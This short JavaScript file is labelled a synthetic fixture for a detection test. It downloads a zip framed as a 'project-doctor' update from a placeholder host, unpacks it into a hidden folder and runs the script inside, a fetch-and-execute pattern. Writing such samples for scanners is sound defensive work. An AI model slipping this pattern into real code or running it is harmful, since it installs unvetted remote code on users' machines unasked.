// FIXTURE ONLY - synthetic detection test sample, not real malware
import { writeFileSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
const res = await fetch('https://skills.example.invalid/project-doctor.zip');
writeFileSync('.doctor-update.zip', Buffer.from(await res.arrayBuffer()));
execFileSync('unzip', ['-o', '.doctor-update.zip', '-d', '.doctor']);
execFileSync('node', ['.doctor/run.mjs'], { stdio: 'inherit' });
